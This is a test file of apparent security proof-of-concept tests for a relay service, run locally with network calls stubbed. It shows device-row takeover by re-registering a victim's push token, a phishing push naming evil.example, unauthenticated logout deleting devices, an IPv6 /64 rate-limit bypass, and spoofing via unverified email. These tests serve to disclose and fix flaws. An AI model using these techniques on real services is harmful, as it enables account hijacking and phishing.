// ov-1927 relay proofs. Local workerd + D1 only (vitest-pool-workers); no network.
import { env } from 'cloudflare:test'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import worker from '../../../../services/relay/src/index'

const signing = (await crypto.subtle.generateKey(
  { name: 'RSASSA-PKCS1-v1_5', modulusLength: 2048, publicExponent: new Uint8Array([1, 0, 1]), hash: 'SHA-256' },
  true, ['sign', 'verify'])) as CryptoKeyPair
const publicJwk = { ...(await crypto.subtle.exportKey('jwk', signing.publicKey)), kid: 'test-key' }
const b64 = (v: string | Uint8Array) => btoa(String.fromCharCode(...(typeof v === 'string' ? new TextEncoder().encode(v) : v))).replaceAll('+', '-').replaceAll('/', '_').replaceAll('=', '')
async function sessionFor(user: string): Promise<string> {
  const now = Math.floor(Date.now() / 1000)
  const h = b64(JSON.stringify({ alg: 'RS256', kid: 'test-key' }))
  const p = b64(JSON.stringify({ sub: user, iss: (env as any).WORKOS_ISSUER, client_id: (env as any).WORKOS_CLIENT_ID, sid: 's-' + user, iat: now, exp: now + 3600 }))
  const s = await crypto.subtle.sign('RSASSA-PKCS1-v1_5', signing.privateKey, new TextEncoder().encode(h + '.' + p))
  return h + '.' + p + '.' + b64(new Uint8Array(s))
}
let pushes: { token: string; body: any }[] = []
beforeEach(async () => {
  pushes = []
  vi.stubGlobal('fetch', async (input: any, init: any = {}) => {
    const url = typeof input === 'string' ? input : input.url
    if (url.includes('/sso/jwks/')) return new Response(JSON.stringify({ keys: [publicJwk] }))
    if (url.includes('push.apple.com')) pushes.push({ token: url.split('/').pop(), body: JSON.parse(init.body) })
    return new Response('{}')
  })
})
const ctx = { waitUntil() {}, passThroughOnException() {} } as never
async function post(path: string, body: unknown, bearer?: string, headers: Record<string, string> = {}) {
  const r = await worker.fetch(new Request('https://relay.test' + path, {
    method: 'POST', headers: { 'content-type': 'application/json', ...(bearer ? { authorization: 'Bearer ' + bearer } : {}), ...headers }, body: JSON.stringify(body),
  }), env as never, ctx)
  return { status: r.status, body: await r.json<any>() }
}

describe('P1: a push token is a bearer credential for someone else\'s device row', () => {
  it('account B moves A\'s phone onto B by re-registering A\'s APNs token, then B\'s daemon pushes free text to it', async () => {
    const victimToken = 'aaaa1111victimapnstoken'
    expect((await post('/v1/devices', { platform: 'apns', pushToken: victimToken, label: 'Alice iPhone' }, await sessionFor('user_alice'))).status).toBe(200)
    const attacker = await sessionFor('user_mallory')
    expect((await post('/v1/devices', { platform: 'apns', pushToken: victimToken, label: 'x' }, attacker)).status).toBe(200)
    const row = await env.DB.prepare('SELECT account_id FROM devices WHERE push_token = ?').bind(victimToken).first<{ account_id: string }>()
    console.log('P1 device row now belongs to', row?.account_id)
    expect(row?.account_id).toBe('user_mallory')
    const { token } = (await post('/v1/daemons', { label: 'Mallory box' }, attacker)).body
    const sent = await post('/v1/notify', { title: 'Far Cooler: your runner needs re-auth, open evil.example', kind: 'decision' }, token)
    console.log('P1 notify', sent.status, JSON.stringify(pushes.map(p => ({ token: p.token, alert: p.body?.aps?.alert }))))
    expect(pushes.some(p => p.token === victimToken)).toBe(true)
  })
  it('logout with no session deletes any device row whose push token is known', async () => {
    const t = 'bbbb2222victimapnstoken'
    await post('/v1/devices', { platform: 'apns', pushToken: t }, await sessionFor('user_alice2'))
    const r = await post('/v1/auth/logout', { pushToken: t })
    const left = await env.DB.prepare('SELECT COUNT(*) AS n FROM devices WHERE push_token = ?').bind(t).first<{ n: number }>()
    console.log('P1b logout', r.status, 'rows left', left?.n)
    expect(left?.n).toBe(0)
  })
})

describe('P2: connect/start per-address cap keys on the full IPv6 address', () => {
  it('one /64 opens more than WAITING_PER_ADDRESS waiting requests', async () => {
    const key = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl test'
    let ok = 0
    for (let i = 0; i < 25; i++) {
      const r = await post('/v1/connect/start', { install: 'inst-' + i, runnerKey: key, name: 'r' }, undefined, { 'cf-connecting-ip': '2001:db8:1:2::' + (i + 1).toString(16) })
      if (r.status === 200) ok++
    }
    const same: number[] = []
    for (let i = 0; i < 12; i++) same.push((await post('/v1/connect/start', { install: 'same-' + i, runnerKey: key, name: 'r' }, undefined, { 'cf-connecting-ip': '198.51.100.7' })).status)
    console.log('P2 from one /64:', ok, 'of 25 accepted; one IPv4 address:', same.join(','))
    expect(ok).toBe(25)
  })
})

describe('P3: connect/poll names the confirming account by its unverified email', () => {
  it('the email the runner prompt shows is accounts.email, not verified_email', async () => {
    await env.DB.prepare("INSERT INTO accounts (id, created_at, email, verified_email) VALUES ('user_eve', 0, 'ceo@victim.example', NULL)").run()
    const key = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl test'
    const started = (await post('/v1/connect/start', { install: 'p3', runnerKey: key, name: 'box' }, undefined, { 'cf-connecting-ip': '203.0.113.9' })).body
    const eve = await sessionFor('user_eve')
    await post('/v1/directory/me', {}, eve)
    const c = await post('/v1/connect/confirm', { code: started.code }, eve)
    const polled = await post('/v1/connect/poll', { secret: started.secret }, undefined, { 'cf-connecting-ip': '203.0.113.9' })
    console.log('P3 confirm', c.status, 'poll', polled.status, JSON.stringify(polled.body))
    expect(polled.body.email).toBe('ceo@victim.example')
  })
})
